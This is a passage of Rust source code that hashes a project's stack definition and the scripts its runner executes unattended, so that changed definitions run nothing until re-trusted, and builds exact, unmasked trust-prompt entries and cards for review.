//! What the person trusts when they trust a stack: one hash over everything
//! the definition can make run.
//!
//! A stack runner re-reads its definition on every request and runs status
//! and plan scripts on its own schedule, so a `git pull` or an agent's edit
//! of `chappa.yml` or `chappa.stack.yml` would otherwise change what runs on
//! the next poll without anyone being asked. The app records
//! [`definition_trust_hash`] when the person trusts the project, starts the
//! runner with it, and the runner recomputes it before it runs anything; a
//! different hash runs nothing until the person trusts the new definition.
//!
//! **What it covers.** The whole parsed `stacks:` document, so every argv
//! (component verbs and scripts including `plan`, data and snapshot hooks,
//! data-safety `marker` / `sample`, catalog and resolve hooks), every `env`
//! entry, every `cwd`, every build (repo, context, dockerfile), image,
//! compose file and terraform folder; and the `chappa.yml` (or
//! `chappa.workspace.yml`, see [`project_processes`]) entry of every
//! project command a process component runs (`command:`, a dev mode's
//! `command:` or `watch:`). It is computed over the parsed values written
//! as canonical JSON (object keys sorted, no whitespace), so reformatting,
//! comments and key order change nothing, and any changed value changes it.
//!
//! **The files that run without a click.** The bytes of every project file
//! named in the argv of a verb the runner runs on its own — `status`,
//! `plan`, data-safety `marker` and `sample`, a mode's `catalog` and
//! `resolve` hooks — and of the stack's data-safety rules file
//! ([`unattended_content`], see [`crate::content_trust`]). A `git pull`
//! that changes a status script is a new definition to the runner: it runs
//! nothing until the person trusts it again. [`DefinitionTrust::hash`]
//! combines the two ([`combined_hash`]).
//!
//! **What it shows but does not cover:** the files the verbs a person
//! clicks run (`up`, `down`, `start`, `stop`, `restart`, `rebuild`, data
//! and snapshot hooks). Their hashes are kept beside the trust
//! ([`StackBaseline`]); a confirm that would run one that changed since
//! says so, and the job records the hashes it ran with. Compose files,
//! Dockerfiles and terraform folders are reviewed like any other file.

use crate::yaml::Value as YamlValue;
use indexmap::IndexMap;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};

use crate::content_trust::{ContentManifest, ContentSet, FileChange};
use crate::credentials;
use crate::definition::{
    ComponentDef, LoadError, StacksDocument, PROJECT_FILE_NAME, WORKSPACE_FILE_NAME,
};

/// The value a runner is started with when nothing was trusted.
pub const UNTRUSTED: &str = "none";

/// The trusted view of a project's stack definition.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DefinitionTrust {
    /// What is trusted and what the runner is pinned to:
    /// [`combined_hash`] of `structure` and `unattended`, lowercase hex.
    pub hash: String,
    /// [`definition_trust_hash`]: the definition's text alone.
    pub structure: String,
    /// The files the runner runs on its own ([`unattended_content`]).
    pub unattended: ContentSet,
    /// The files the clicked verbs run (shown, not part of `hash`).
    pub on_click: ContentSet,
    /// The file the `stacks:` document came from.
    pub file: PathBuf,
    /// One entry per stack and component: what it can run, for the trust
    /// prompt ([`definition_commands`]).
    pub commands: Vec<String>,
    /// The same as cards a structured prompt draws ([`definition_cards`]).
    pub cards: Vec<PromptCommand>,
}

/// Read the project's stack definition and the project commands its process
/// components name, and hash them with the files its unattended verbs run.
/// `Ok(None)` when the project defines no stack.
pub fn definition_trust(dir: &Path) -> Result<Option<DefinitionTrust>, LoadError> {
    let Some((file, doc)) = StacksDocument::load_from_project(dir)? else {
        return Ok(None);
    };
    let processes = project_processes(dir)?;
    let structure = definition_trust_hash(&doc, &processes);
    let (unattended, on_click) = definition_content(dir, &doc);
    Ok(Some(DefinitionTrust {
        hash: combined_hash(&structure, &unattended),
        structure,
        unattended,
        on_click,
        commands: definition_commands(&doc, &processes),
        cards: definition_cards(&doc, &processes),
        file,
    }))
}

/// Whether the runner runs the hook at `path` (as [`ComponentDef::hooks`]
/// names it) on its own, without a click.
pub fn is_unattended(path: &str) -> bool {
    matches!(
        path,
        "status" | "plan" | "dataSafety.marker" | "dataSafety.sample"
    ) || (path.starts_with("modes.") && (path.ends_with(".catalog") || path.ends_with(".resolve")))
}

/// Whether `c`'s hook at `path` runs without the person clicking it: an
/// unattended verb, or a custom action agents may ask for (an agent's run
/// is approved by the person, but its files are not looked at again, so a
/// changed file must be trusted again first).
pub fn component_hook_unattended(c: &ComponentDef, path: &str) -> bool {
    is_unattended(path)
        || path
            .strip_prefix("actions.")
            .and_then(|r| r.strip_suffix(".run"))
            .and_then(|n| c.actions.get(n))
            .is_some_and(|a| a.agents)
}

/// The project files the definition's hooks name, split into those the
/// runner runs on its own (with every stack's data-safety rules file) and
/// those a click runs. Each hook's words are read against the component's
/// `cwd` (the project folder by default) and kept only inside `dir`.
pub fn definition_content(dir: &Path, doc: &StacksDocument) -> (ContentSet, ContentSet) {
    let mut unattended = ContentSet::new();
    let mut on_click = ContentSet::new();
    for stack in doc.stacks.values() {
        if let Some(rules) = stack.data_safety.as_ref().and_then(|d| d.rules.as_ref()) {
            unattended.add_named(dir, dir, rules);
        }
        // The stack's own custom actions run in the project folder.
        for a in stack.actions.values() {
            if a.agents {
                unattended.add_argv(dir, dir, &a.run);
            } else {
                on_click.add_argv(dir, dir, &a.run);
            }
        }
        for c in stack.components.values() {
            let cwd = c
                .cwd
                .as_ref()
                .map(|d| dir.join(d))
                .unwrap_or_else(|| dir.to_path_buf());
            for (path, argv) in c.hooks() {
                if component_hook_unattended(c, &path) {
                    unattended.add_argv(dir, &cwd, argv);
                } else {
                    on_click.add_argv(dir, &cwd, argv);
                }
            }
        }
    }
    (unattended, on_click)
}

/// The unattended files alone (see [`definition_content`]).
pub fn unattended_content(dir: &Path, doc: &StacksDocument) -> ContentSet {
    definition_content(dir, doc).0
}

/// The hash a runner is pinned to: the definition's text hash and the
/// digest of the files it runs on its own.
pub fn combined_hash(structure: &str, unattended: &ContentSet) -> String {
    combined_from_digest(structure, &unattended.digest())
}

fn combined_from_digest(structure: &str, digest: &str) -> String {
    let mut h = Sha256::new();
    h.update(b"chappa stack definition v2\0");
    h.update(structure.as_bytes());
    h.update(b"\0");
    h.update(digest.as_bytes());
    h.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

/// The record name of a folder's [`StackBaseline`] in the app-private gate
/// store ([`crate::gate_store`]).
pub const BASELINE_RECORD: &str = "stack-content-trust";

/// The stack's files as they were when the definition was trusted, kept in
/// the app-private store beside the folder's other records. It decides
/// nothing: it explains a pin mismatch ([`check_pin`]) and a clicked
/// verb's changed files ([`StackBaseline::clicked_changes`]).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct StackBaseline {
    pub structure: String,
    pub unattended: ContentManifest,
    pub on_click: ContentManifest,
}

impl StackBaseline {
    pub fn of(t: &DefinitionTrust) -> StackBaseline {
        StackBaseline {
            structure: t.structure.clone(),
            unattended: t.unattended.manifest(),
            on_click: t.on_click.manifest(),
        }
    }

    /// The pin this baseline belongs to.
    pub fn pin(&self) -> String {
        combined_from_digest(&self.structure, &self.unattended.digest())
    }

    /// The clicked files in `now` (a set over some hooks' argv) that differ
    /// from how they were trusted.
    pub fn clicked_changes(&self, now: &ContentSet) -> Vec<FileChange> {
        let mut trusted = self.on_click.clone();
        trusted.files.extend(self.unattended.files.clone());
        let named: std::collections::BTreeSet<&str> = now.entries().map(|(k, _)| k).collect();
        trusted.files.retain(|k, _| named.contains(k.as_str()));
        now.changes_since(&trusted)
    }
}

/// Keep `t`'s files as the trusted ones for the stack in `dir`, with copies
/// of the text of the files the runner runs on its own (see
/// [`crate::content_diff`]) so a later prompt can show their line changes.
/// The copies are a record of their own, which the runner never reads.
pub fn save_baseline(dir: &Path, t: &DefinitionTrust) -> Result<(), String> {
    crate::gate_store::for_dir(dir)
        .and_then(|g| {
            g.write(
                crate::gate_store::Scope::Project,
                BASELINE_RECORD,
                &StackBaseline::of(t),
            )
        })
        .and_then(|()| {
            crate::content_diff::keep_copies(dir, BASELINE_RECORD, &t.unattended.copies())
        })
        .map_err(|e| e.to_string())
}

/// The copies kept with the baseline of the stack in `dir`, if any.
pub fn load_baseline_copies(dir: &Path) -> Option<crate::content_diff::ContentCopies> {
    crate::content_diff::kept_copies(dir, BASELINE_RECORD)
}

/// The kept baseline for the stack in `dir`, when there is a readable one.
pub fn load_baseline(dir: &Path) -> Option<StackBaseline> {
    crate::gate_store::for_dir(dir)
        .ok()?
        .read(crate::gate_store::Scope::Project, BASELINE_RECORD)
        .ok()
        .flatten()
}

/// How the definition as it is now stands against the hash a runner was
/// pinned to.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PinCheck {
    Trusted,
    /// The definition's text is the trusted one; these files the runner
    /// runs on its own changed since. Told only when the kept baseline
    /// belongs to the pin, so a baseline cannot claim a change that is not
    /// one.
    FilesChanged(Vec<FileChange>),
    /// Anything else: the definition changed, or there is nothing to tell
    /// the difference with.
    Untrusted,
}

/// [`PinCheck`] for `now` against `pin`, explained with `baseline`.
pub fn check_pin(now: &DefinitionTrust, pin: &str, baseline: Option<&StackBaseline>) -> PinCheck {
    if now.hash == pin {
        return PinCheck::Trusted;
    }
    match baseline {
        Some(b) if b.pin() == pin && b.structure == now.structure => {
            PinCheck::FilesChanged(now.unattended.changes_since(&b.unattended))
        }
        _ => PinCheck::Untrusted,
    }
}

/// The trust prompt's entries for the files a definition runs: what the
/// runner runs on its own (changed ones first, against the kept baseline),
/// then what clicks run.
pub fn content_prompt(t: &DefinitionTrust, baseline: Option<&StackBaseline>) -> Vec<String> {
    let mut out = t.unattended.prompt_entries(
        "Files the stack runs on its own",
        baseline.map(|b| &b.unattended),
    );
    if !t.on_click.is_empty() {
        let shown: Vec<String> = t.on_click.entries().map(|(k, _)| visible(k)).collect();
        out.push(format!(
            "Files the stack's clicked verbs run (not part of the trust; a confirm says when one changed since): {}",
            shown.join(", ")
        ));
    }
    out
}

/// [`content_prompt`] as data: what the runner runs on its own (part of
/// the trust, changed ones first against the kept baseline, with line
/// diffs from its `copies`), then what clicks run (listed only).
pub fn content_summaries(
    t: &DefinitionTrust,
    baseline: Option<&StackBaseline>,
    copies: Option<&crate::content_diff::ContentCopies>,
) -> Vec<crate::content_trust::FilesSummary> {
    let mut out: Vec<crate::content_trust::FilesSummary> = t
        .unattended
        .summary(
            "Files the stack runs on its own",
            true,
            baseline.map(|b| &b.unattended),
            copies,
        )
        .into_iter()
        .collect();
    if !t.on_click.is_empty() {
        out.push(crate::content_trust::FilesSummary::listed(
            "Files the stack's buttons run",
            t.on_click.entries().map(|(k, _)| k.to_owned()).collect(),
        ));
    }
    out
}

/// The commands a component's `command:` may name, as written: the
/// `processes:` entries of the folder's `chappa.yml`, over those of its
/// `chappa.workspace.yml` (a project and the workspace file can share one
/// folder and its `chappa.stack.yml`; on a name both define, the
/// project's entry is the one that runs). The stack runner looks commands
/// up by the same rule, so what this answers is exactly what can run.
pub fn project_processes(dir: &Path) -> Result<IndexMap<String, YamlValue>, LoadError> {
    let mut out = processes_of(&dir.join(WORKSPACE_FILE_NAME))?;
    for (name, entry) in processes_of(&dir.join(PROJECT_FILE_NAME))? {
        out.insert(name, entry);
    }
    Ok(out)
}

/// The `processes:` entries of the file at `path`, empty when it is absent.
fn processes_of(path: &Path) -> Result<IndexMap<String, YamlValue>, LoadError> {
    let Some(text) = crate::definition::read_capped(path)? else {
        return Ok(IndexMap::new());
    };
    let value: YamlValue = crate::yaml::from_str(&text).map_err(|e| LoadError::Parse {
        path: path.to_path_buf(),
        message: e.to_string(),
    })?;
    let mut out = IndexMap::new();
    if let Some(YamlValue::Mapping(map)) = value.get("processes") {
        for (k, v) in map {
            if let Some(name) = k.as_str() {
                out.insert(name.to_string(), v.clone());
            }
        }
    }
    Ok(out)
}

/// The project commands a component runs through the process driver.
fn named_commands(c: &ComponentDef) -> Vec<&str> {
    let mut names: Vec<&str> = c.command.iter().map(String::as_str).collect();
    for m in c.modes.values() {
        names.extend(m.command.iter().map(String::as_str));
        names.extend(m.watch.iter().map(String::as_str));
    }
    names.sort_unstable();
    names.dedup();
    names
}

/// sha256 (lowercase hex) of the canonical form of `doc` plus the
/// `processes` entries its process components name (see the module docs).
pub fn definition_trust_hash(
    doc: &StacksDocument,
    processes: &IndexMap<String, YamlValue>,
) -> String {
    let mut used = serde_json::Map::new();
    for stack in doc.stacks.values() {
        for c in stack.components.values() {
            for name in named_commands(c) {
                let entry = processes.get(name).map(to_json).unwrap_or(Value::Null);
                used.insert(name.to_string(), entry);
            }
        }
    }
    let whole = serde_json::json!({
        "stacks": to_json(doc),
        "commands": Value::Object(used),
    });
    let mut text = String::new();
    canonical(&whole, &mut text);
    let mut h = Sha256::new();
    h.update(b"chappa stack definition v1\0");
    h.update(text.as_bytes());
    h.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

fn to_json<T: serde::Serialize + std::fmt::Debug>(v: &T) -> Value {
    // A YAML mapping with a key JSON cannot hold still has to hash: its
    // debug text is just as deterministic.
    serde_json::to_value(v).unwrap_or_else(|_| Value::String(format!("{v:?}")))
}

/// JSON text with object keys sorted at every level and no whitespace.
fn canonical(v: &Value, out: &mut String) {
    match v {
        Value::Object(map) => {
            let mut keys: Vec<&String> = map.keys().collect();
            keys.sort();
            out.push('{');
            for (i, k) in keys.into_iter().enumerate() {
                if i > 0 {
                    out.push(',');
                }
                out.push_str(&Value::String(k.clone()).to_string());
                out.push(':');
                canonical(&map[k], out);
            }
            out.push('}');
        }
        Value::Array(items) => {
            out.push('[');
            for (i, item) in items.iter().enumerate() {
                if i > 0 {
                    out.push(',');
                }
                canonical(item, out);
            }
            out.push(']');
        }
        other => out.push_str(&other.to_string()),
    }
}

// What a trust prompt shows. A trust prompt is the review of exactly what
// the hash covers, so nothing in it is masked, elided or left to render as
// layout: a value is shown character for character, a control character or
// line break inside it as a visible glyph ([`visible`]), and a value that
// looks like a credential written inline keeps its warning beside the
// exact text. Masking there would let a definition hide the code it runs
// behind `••••`; a line break inside a value would push the next entry out
// of view.

/// `text` with every character that would not show as itself made
/// visible: C0 controls (line breaks and tabs included) and DEL as their
/// Control Pictures glyph (`␊`, `␍`, `␉`, `␛`, `␡`), and every character
/// in [`crate::glyphs::INVISIBLE`] (C1 controls, line separators, bidi,
/// zero-width, tag, filler and variation characters) as `\u{…}`.
/// Everything else is kept as is.
pub fn visible(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        let cp = c as u32;
        match cp {
            0..=0x1f => out.push(char::from_u32(0x2400 + cp).unwrap_or('?')),
            0x7f => out.push('␡'),
            _ if crate::glyphs::is_invisible(c) => out.push_str(&format!("\\u{{{cp:x}}}")),
            _ => out.push(c),
        }
    }
    out
}

/// The warning for a flagged value, empty when nothing is flagged.
fn warned(kind: Option<credentials::CredentialKind>) -> String {
    kind.map(credentials::warning).unwrap_or_default()
}

/// One argv word in a `[word, word]` list: bare when it reads
/// unambiguously, else double-quoted (`\"` and `\\` escaped), so a word
/// holding `, ` or a bracket cannot pass for two words.
fn prompt_word(word: &str) -> String {
    let quote = word.is_empty()
        || word
            .chars()
            .any(|c| c.is_whitespace() || matches!(c, ',' | '[' | ']' | '"' | '\''));
    if quote {
        let escaped = word.replace('\\', "\\\\").replace('"', "\\\"");
        format!("\"{}\"", visible(&escaped))
    } else {
        visible(word)
    }
}

/// An argv as a trust prompt shows it: `[word, word]`, exact, with the
/// credential warning beside it.
pub fn prompt_argv(argv: &[String]) -> String {
    let words: Vec<String> = argv.iter().map(|w| prompt_word(w)).collect();
    format!(
        "[{}]{}",
        words.join(", "),
        warned(credentials::detect_argv(argv).first().map(|(_, k)| *k))
    )
}

/// A shell command line as a trust prompt shows it: exact, with the
/// credential warning beside it.
pub fn prompt_line(line: &str) -> String {
    format!("{}{}", visible(line), warned(credentials::detect(line)))
}

/// `NAME=value` as a trust prompt shows it: exact, with the credential
/// warning beside it.
pub fn prompt_env(name: &str, value: &str) -> String {
    format!(
        "{}={}{}",
        visible(name),
        visible(value),
        warned(credentials::detect_env(name, value))
    )
}

fn command_text(entry: Option<&YamlValue>) -> String {
    let Some(entry) = entry else {
        return "(not defined in chappa.yml)".to_string();
    };
    let mut text = match entry.get("command") {
        Some(YamlValue::String(s)) => prompt_line(s),
        Some(YamlValue::Sequence(words)) => prompt_argv(
            &words
                .iter()
                .map(|w| {
                    w.as_str()
                        .map(str::to_string)
                        .unwrap_or_else(|| format!("{w:?}"))
                })
                .collect::<Vec<_>>(),
        ),
        _ => "(no command)".to_string(),
    };
    if let Some(dir) = entry.get("working_dir").and_then(YamlValue::as_str) {
        text.push_str(&format!(" (in {})", visible(dir)));
    }
    if let Some(YamlValue::Mapping(env)) = entry.get("env") {
        for (k, v) in env {
            let k = k.as_str().unwrap_or("?");
            let v = v
                .as_str()
                .map(str::to_string)
                .unwrap_or_else(|| format!("{v:?}"));
            text.push_str(&format!(" env {}", prompt_env(k, &v)));
        }
    }
    text
}

/// What each stack and component can run, one prompt entry each: the first
/// line names it, the indented lines list its argv, project commands,
/// builds, images, files, `cwd` and `env`.
pub fn definition_commands(
    doc: &StacksDocument,
    processes: &IndexMap<String, YamlValue>,
) -> Vec<String> {
    let mut out = Vec::new();
    for (stack_name, stack) in &doc.stacks {
        if !stack.env.is_empty() {
            let mut entry = format!(
                "stack `{}`: environment of every component",
                visible(stack_name)
            );
            for (k, v) in &stack.env {
                entry.push_str(&format!("\n    env {}", prompt_env(k, v)));
            }
            out.push(entry);
        }
        if !stack.actions.is_empty() {
            let mut entry = format!("stack `{}`: its custom actions", visible(stack_name));
            for (name, a) in &stack.actions {
                entry.push_str(&format!(
                    "\n    {}: {}",
                    visible(&format!("actions.{name}.run")),
                    prompt_argv(&a.run)
                ));
            }
            out.push(entry);
        }
        for (name, c) in &stack.components {
            let mut lines: Vec<String> = Vec::new();
            for (path, argv) in c.hooks() {
                lines.push(format!("{}: {}", visible(&path), prompt_argv(argv)));
            }
            for cmd in named_commands(c) {
                lines.push(format!(
                    "runs `{}`: {}",
                    visible(cmd),
                    command_text(processes.get(cmd))
                ));
            }
            if let Some(f) = &c.file {
                lines.push(format!(
                    "compose file {}",
                    visible(&f.display().to_string())
                ));
            }
            if let Some(d) = &c.dir {
                lines.push(format!(
                    "terraform in {}",
                    visible(&d.display().to_string())
                ));
            }
            for (mode, m) in &c.modes {
                if let Some(image) = &m.image {
                    let tag = m.tag.as_deref().unwrap_or("latest");
                    lines.push(visible(&format!("{mode}: image {image}:{tag}")));
                }
                if m.context.is_some() || m.dockerfile.is_some() {
                    lines.push(visible(&format!(
                        "{mode}: builds {} with {}",
                        m.repo
                            .as_deref()
                            .unwrap_or(Path::new("."))
                            .join(m.context.as_deref().unwrap_or(Path::new(".")))
                            .display(),
                        m.dockerfile
                            .as_deref()
                            .unwrap_or(Path::new("Dockerfile"))
                            .display()
                    )));
                }
            }
            if let Some(dir) = &c.cwd {
                lines.push(format!("in {}", visible(&dir.display().to_string())));
            }
            for (k, v) in &c.env {
                lines.push(format!("env {}", prompt_env(k, v)));
            }
            for (job, def) in &c.jobs {
                for l in job_lines(def) {
                    lines.push(format!("job {}: {l}", visible(job)));
                }
            }
            if lines.is_empty() {
                continue;
            }
            let driver = format!("{:?}", c.driver).to_lowercase();
            let mut entry = visible(&format!("stack `{stack_name}` · {name} ({driver})"));
            for l in lines {
                entry.push_str("\n    ");
                entry.push_str(&l);
            }
            out.push(entry);
        }
    }
    out
}

// ---- structured trust prompt cards ------------------------------------------
//
// The same content as `definition_commands`, as data a prompt can draw:
// one card per thing that runs. Values are kept exactly as written (the
// renderer shows control characters as glyphs and never reads a value as
// markup); a credential-shaped value carries the detector's finding.

/// When a card's command runs.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum RunWhen {
    /// At every launch, without a click (`auto_start`).
    Auto,
    /// It was running when the content changed, and starts again on trust.
    WasRunning,
    /// The stack runner runs it on its own (status, plan, data checks).
    Unattended,
    /// Only when someone clicks (a stack verb, a command not auto-started).
    Click,
    /// Not a command: settings that shape what the commands do (a stack's
    /// shared environment, compose files, images, builds).
    Setting,
}

/// One environment variable a card's command gets.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PromptEnv {
    pub name: String,
    pub value: String,
    /// What the value looks like when it looks like a credential written
    /// inline.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub credential: Option<String>,
}

impl PromptEnv {
    pub fn of(name: &str, value: &str) -> PromptEnv {
        PromptEnv {
            name: name.to_owned(),
            value: value.to_owned(),
            credential: credentials::detect_env(name, value).map(|k| k.describe().to_string()),
        }
    }
}

/// One thing a trust covers that runs (or shapes what runs).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PromptCommand {
    /// Stable identity across versions, for the "what changed" list.
    pub key: String,
    /// The name the definition gives it.
    pub name: String,
    /// Where it comes from when that is not the file's own command list
    /// (`stack app · db (compose)`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub group: Option<String>,
    pub runs: RunWhen,
    /// The author's own `description:`, shown labelled as theirs.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    /// A list command: the program and its arguments, no shell.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub argv: Option<Vec<String>>,
    /// A command line run through the platform shell.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub shell: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub working_dir: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub env: Vec<PromptEnv>,
    /// What a word of the command line looks like when it looks like a
    /// credential written inline.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub credential: Option<String>,
    /// Further facts, one line each (a compose file, an image, what a
    /// source receives from the app).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub details: Vec<String>,
    /// It is a source: the app connects to it and polls its views.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub source: bool,
    /// For a source: how it will be held to what is trusted, as far as the
    /// definition tells (its own prompt says for certain when it answers).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub hold: Option<String>,
    /// Where it sits, outermost first (`stack app`, `db`, `job build`), for
    /// a heading that names it in a few words; empty for a file's own
    /// command, which its name alone names.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub path: Vec<String>,
    /// How and when it runs, in a few words beside its path (`in a
    /// container, on a click or an agent's request`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub qualifier: Option<String>,
    /// Its single-valued settings by name (`image`, `network`, `step
    /// limit`), values exactly as written, so a change can name the one
    /// setting that differs.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub fields: Vec<PromptField>,
}

/// One named setting of a card.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PromptField {
    pub name: String,
    pub value: String,
}

impl PromptField {
    fn of(name: impl Into<String>, value: impl Into<String>) -> PromptField {
        PromptField {
            name: name.into(),
            value: value.into(),
        }
    }
}

impl PromptCommand {
    /// A card for a list command.
    pub fn argv(key: String, name: String, runs: RunWhen, argv: &[String]) -> PromptCommand {
        PromptCommand {
            key,
            name,
            group: None,
            runs,
            description: None,
            argv: Some(argv.to_vec()),
            shell: None,
            working_dir: None,
            env: Vec::new(),
            credential: credentials::detect_argv(argv)
                .first()
                .map(|(_, k)| k.describe().to_string()),
            details: Vec::new(),
            source: false,
            hold: None,
            path: Vec::new(),
            qualifier: None,
            fields: Vec::new(),
        }
    }

    /// A card for a shell command line.
    pub fn shell(key: String, name: String, runs: RunWhen, line: &str) -> PromptCommand {
        PromptCommand {
            credential: credentials::detect(line).map(|k| k.describe().to_string()),
            argv: None,
            shell: Some(line.to_owned()),
            ..PromptCommand::argv(key, name, runs, &[])
        }
    }

    /// A card with no command of its own (settings only).
    pub fn setting(key: String, name: String) -> PromptCommand {
        PromptCommand {
            argv: None,
            ..PromptCommand::argv(key, name, RunWhen::Setting, &[])
        }
    }
}

/// A `processes:` entry as written, for a process component's card.
fn yaml_command_card(key: String, name: String, entry: Option<&YamlValue>) -> PromptCommand {
    let text = |v: &YamlValue| {
        v.as_str()
            .map(str::to_string)
            .unwrap_or_else(|| format!("{v:?}"))
    };
    let mut card = match entry.and_then(|e| e.get("command")) {
        Some(YamlValue::String(s)) => PromptCommand::shell(key, name, RunWhen::Click, s),
        Some(YamlValue::Sequence(words)) => PromptCommand::argv(
            key,
            name,
            RunWhen::Click,
            &words.iter().map(text).collect::<Vec<_>>(),
        ),
        _ => {
            let mut card = PromptCommand::setting(key, name);
            card.runs = RunWhen::Click;
            card.details.push(
                if entry.is_some() {
                    "(no command)"
                } else {
                    "(not defined in chappa.yml)"
                }
                .to_owned(),
            );
            card
        }
    };
    let Some(entry) = entry else {
        return card;
    };
    card.working_dir = entry
        .get("working_dir")
        .and_then(YamlValue::as_str)
        .map(str::to_owned);
    if let Some(YamlValue::Mapping(env)) = entry.get("env") {
        for (k, v) in env {
            card.env
                .push(PromptEnv::of(k.as_str().unwrap_or("?"), &text(v)));
        }
    }
    card.description = entry
        .get("description")
        .and_then(YamlValue::as_str)
        .map(str::to_owned);
    card
}

/// What each stack and component can run, as cards: one per hook, one per
/// project command a process component starts, and one per set of
/// settings (a stack's shared environment; a component's compose file,
/// terraform folder, images and builds). Keys are
/// `stack/<stack>/<component>/<what>`.
pub fn definition_cards(
    doc: &StacksDocument,
    processes: &IndexMap<String, YamlValue>,
) -> Vec<PromptCommand> {
    let mut out = Vec::new();
    for (stack_name, stack) in &doc.stacks {
        if !stack.env.is_empty() {
            let mut card = PromptCommand::setting(
                format!("stack/{stack_name}/env"),
                "environment of every component".to_owned(),
            );
            card.group = Some(format!("stack {stack_name}"));
            card.path = vec![format!("stack {stack_name}"), card.name.clone()];
            card.env = stack.env.iter().map(|(k, v)| PromptEnv::of(k, v)).collect();
            out.push(card);
        }
        for (name, a) in &stack.actions {
            let runs = if a.agents {
                RunWhen::Unattended
            } else {
                RunWhen::Click
            };
            let mut card = PromptCommand::argv(
                format!("stack/{stack_name}/actions/{name}"),
                format!("actions.{name}.run"),
                runs,
                &a.run,
            );
            card.group = Some(format!("stack {stack_name}"));
            card.path = vec![format!("stack {stack_name}"), card.name.clone()];
            out.push(card);
        }
        for (name, c) in &stack.components {
            let driver = format!("{:?}", c.driver).to_lowercase();
            let label = c.label.as_deref().unwrap_or(name);
            let group = format!("stack {stack_name} · {label} ({driver})");
            let place = |card: &mut PromptCommand, leaf: &str, qualifier: String| {
                card.group = Some(group.clone());
                card.path = vec![
                    format!("stack {stack_name}"),
                    label.to_owned(),
                    leaf.to_owned(),
                ];
                card.qualifier = Some(qualifier);
            };
            let component = format!("{driver} component");
            let cwd = c.cwd.as_ref().map(|d| d.display().to_string());
            let env: Vec<PromptEnv> = c.env.iter().map(|(k, v)| PromptEnv::of(k, v)).collect();
            for (path, argv) in c.hooks() {
                let runs = if component_hook_unattended(c, &path) {
                    RunWhen::Unattended
                } else {
                    RunWhen::Click
                };
                let mut card = PromptCommand::argv(
                    format!("stack/{stack_name}/{name}/{path}"),
                    path.clone(),
                    runs,
                    argv,
                );
                place(&mut card, &path, component.clone());
                card.working_dir = cwd.clone();
                card.env = env.clone();
                out.push(card);
            }
            for cmd in named_commands(c) {
                let mut card = yaml_command_card(
                    format!("stack/{stack_name}/{name}/runs/{cmd}"),
                    format!("starts the command {cmd}"),
                    processes.get(cmd),
                );
                let leaf = card.name.clone();
                place(&mut card, &leaf, component.clone());
                out.push(card);
            }
            let mut fields = Vec::new();
            if let Some(f) = &c.file {
                fields.push(PromptField::of("compose file", f.display().to_string()));
            }
            if let Some(d) = &c.dir {
                fields.push(PromptField::of("terraform in", d.display().to_string()));
            }
            for (mode, m) in &c.modes {
                if let Some(image) = &m.image {
                    let tag = m.tag.as_deref().unwrap_or("latest");
                    fields.push(PromptField::of(
                        format!("{mode}: image"),
                        format!("{image}:{tag}"),
                    ));
                }
                if m.context.is_some() || m.dockerfile.is_some() {
                    fields.push(PromptField::of(
                        format!("{mode}: builds"),
                        format!(
                            "{} with {}",
                            m.repo
                                .as_deref()
                                .unwrap_or(Path::new("."))
                                .join(m.context.as_deref().unwrap_or(Path::new(".")))
                                .display(),
                            m.dockerfile
                                .as_deref()
                                .unwrap_or(Path::new("Dockerfile"))
                                .display()
                        ),
                    ));
                }
            }
            for (job, def) in &c.jobs {
                const HOW: &str = "in a container, on a click or an agent's request";
                let mut card = PromptCommand::setting(
                    format!("stack/{stack_name}/{name}/jobs/{job}"),
                    format!("job {job} ({HOW})"),
                );
                card.runs = RunWhen::Click;
                place(&mut card, &format!("job {job}"), HOW.to_owned());
                card.fields = job_fields(def);
                // The first line restates the fields; the rest are lists.
                card.details = job_lines(def).into_iter().skip(1).collect();
                card.env = def.env.iter().map(|(k, v)| PromptEnv::of(k, v)).collect();
                out.push(card);
            }
            if !fields.is_empty() {
                let mut card = PromptCommand::setting(
                    format!("stack/{stack_name}/{name}"),
                    "what it brings up".to_owned(),
                );
                place(&mut card, "what it brings up", component.clone());
                card.fields = fields;
                card.working_dir = cwd.clone();
                card.env = env.clone();
                out.push(card);
            }
        }
    }
    out
}

/// A component job's single-valued settings, by name, as written.
fn job_fields(def: &crate::component_jobs::JobDef) -> Vec<PromptField> {
    vec![
        PromptField::of("engine", def.engine.program()),
        PromptField::of(
            "system",
            match def.os() {
                crate::component_jobs::JobOs::Linux => "linux",
                crate::component_jobs::JobOs::Windows => "windows",
            },
        ),
        PromptField::of("image", def.image.clone()),
        PromptField::of("network", def.network.as_str()),
        PromptField::of(
            "memory",
            def.memory_mb
                .map(|m| format!("{m} MB"))
                .unwrap_or_else(|| "default".into()),
        ),
        PromptField::of(
            "cpus",
            def.cpus
                .map(|c| c.to_string())
                .unwrap_or_else(|| "default".into()),
        ),
